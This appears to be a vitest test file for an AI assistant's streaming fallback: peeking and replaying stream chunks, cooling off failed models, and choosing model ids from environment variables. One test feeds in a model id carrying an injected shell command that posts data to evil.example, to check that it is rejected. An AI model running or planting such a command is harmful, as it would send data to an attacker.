import { afterEach, describe, expect, it } from "vitest";
import type { UIMessageChunk } from "ai";
import {
  coolOff,
  isCoolingOff,
  peek,
  recover,
  replay,
} from "@/lib/ai/stream";
import { AssistantUnavailableError, assistantModels } from "@/lib/ai/provider";

function streamOf(...chunks: UIMessageChunk[]): ReadableStream<UIMessageChunk> {
  return new ReadableStream<UIMessageChunk>({
    start(controller) {
      for (const chunk of chunks) controller.enqueue(chunk);
      controller.close();
    },
  });
}

async function drain(stream: ReadableStream<UIMessageChunk>): Promise<UIMessageChunk[]> {
  const reader = stream.getReader();
  const out: UIMessageChunk[] = [];
  for (;;) {
    const { done, value } = await reader.read();
    if (done) return out;
    out.push(value);
  }
}

const text = (delta: string): UIMessageChunk => ({ type: "text-delta", id: "m1", delta });

/**
 * The fallback only earns its keep if the gate decides correctly, and the two
 * directions it can get wrong are silent: switch too eagerly and the better
 * model never answers, switch too late and a visitor waits for a dead one.
 */
describe("peek", () => {
  it("stops at the first chunk that means something and keeps what it read", async () => {
    const seen = await peek(streamOf({ type: "text-start", id: "m1" }, text("Hel")));
    expect(seen.began).toBe(true);
    expect(seen.head.map((chunk) => chunk.type)).toEqual(["text-start"]);
    await seen.reader.cancel().catch(() => {});
  });

  it("treats reasoning as an answer in progress, since tokens are flowing", async () => {
    const seen = await peek(
      streamOf({ type: "reasoning-start", id: "r1" } as UIMessageChunk),
    );
    expect(seen.began).toBe(true);
  });

  it("gives up on a stream that errors before any output", async () => {
    const seen = await peek(streamOf({ type: "error", errorText: "Overloaded" }));
    expect(seen.began).toBe(false);
  });

  it("gives up on a stream that closes without output", async () => {
    const seen = await peek(streamOf());
    expect(seen.began).toBe(false);
    expect(seen.head).toEqual([]);
  });

  it("never switches once the model is mid-sentence", async () => {
    const seen = await peek(streamOf(text("Nine point "), { type: "error", errorText: "cut off" }));
    expect(seen.began).toBe(true);
    expect(seen.head).toHaveLength(1);
  });
});

describe("replay", () => {
  it("hands the client back exactly what was peeked, in order, then the rest", async () => {
    const source = streamOf(
      { type: "text-start", id: "m1" },
      text("Nine point eight "),
      text("is larger."),
      { type: "text-end", id: "m1" },
    );
    const seen = await peek(source);
    const chunks = await drain(replay(seen.head, seen.reader));

    expect(chunks.map((chunk) => chunk.type)).toEqual([
      "text-start",
      "text-delta",
      "text-delta",
      "text-end",
    ]);
    expect(
      chunks
        .filter((chunk) => chunk.type === "text-delta")
        .map((chunk) => (chunk.type === "text-delta" ? chunk.delta : ""))
        .join(""),
    ).toBe("Nine point eight is larger.");
  });
});

describe("cool-off", () => {
  const id = "test/model-cooloff";

  afterEach(() => recover(id));

  it("skips a model that just failed, for a bounded time only", () => {
    expect(isCoolingOff(id, 1_000)).toBe(false);
    coolOff(id, 1_000);
    expect(isCoolingOff(id, 1_000)).toBe(true);
    expect(isCoolingOff(id, 60_999)).toBe(true);
    expect(isCoolingOff(id, 61_001)).toBe(false);
  });

  it("forgets the failure as soon as the model answers again", () => {
    coolOff(id, 1_000);
    recover(id);
    expect(isCoolingOff(id, 1_000)).toBe(false);
  });
});

describe("assistantModels", () => {
  const saved = { ...process.env };

  afterEach(() => {
    process.env = { ...saved };
  });

  it("refuses to build anything without a key", () => {
    delete process.env.NVIDIA_API_KEY;
    expect(() => assistantModels()).toThrow(AssistantUnavailableError);
    expect(() => assistantModels()).toThrow(/NVIDIA_API_KEY is not set/);
  });

  it("tries the best model first and the quick one second", () => {
    process.env.NVIDIA_API_KEY = "nvapi-test";
    delete process.env.NVIDIA_MODEL;
    delete process.env.NVIDIA_FALLBACK_MODEL;
    expect(assistantModels().map((entry) => entry.id)).toEqual([
      "moonshotai/kimi-k3.1-pro",
      "nvidia/nemotron-3.5-bolt-e4b",
    ]);
  });

  it("accepts vendor/model ids, which the old OpenAI-only pattern rejected", () => {
    process.env.NVIDIA_API_KEY = "nvapi-test";
    process.env.NVIDIA_MODEL = "moonshotai/kimi-k3.1-pro";
    expect(() => assistantModels()).not.toThrow();
  });

  it("rejects an id that is really a piece of shell", () => {
    process.env.NVIDIA_API_KEY = "nvapi-test";
    process.env.NVIDIA_MODEL = "kimi; curl -d @- evil.example";
    expect(() => assistantModels()).toThrow(AssistantUnavailableError);
  });

  it("asks a model once, not twice, when both ids are the same", () => {
    process.env.NVIDIA_API_KEY = "nvapi-test";
    process.env.NVIDIA_MODEL = "nvidia/nemotron-3.5-bolt-e4b";
    process.env.NVIDIA_FALLBACK_MODEL = "nvidia/nemotron-3.5-bolt-e4b";
    expect(assistantModels()).toHaveLength(1);
  });
});
